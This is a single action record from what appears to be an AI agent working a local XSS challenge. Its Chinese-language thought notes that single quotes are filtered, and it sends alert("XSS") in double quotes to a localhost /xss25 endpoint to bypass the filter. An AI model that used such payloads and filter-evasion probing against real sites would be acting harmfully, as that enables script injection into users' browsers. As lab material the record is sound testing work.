# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 单引号被过滤，改用双引号测试alert("XSS")

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 测试双引号是否绕过单引号过滤","directly_call_identifier":"post_alert_double_quote_xss","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"solution=alert(\"XSS\")","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32776/xss25"},"human_readable_thought":"单引号被过滤，改用双引号测试alert(\"XSS\")"}
```

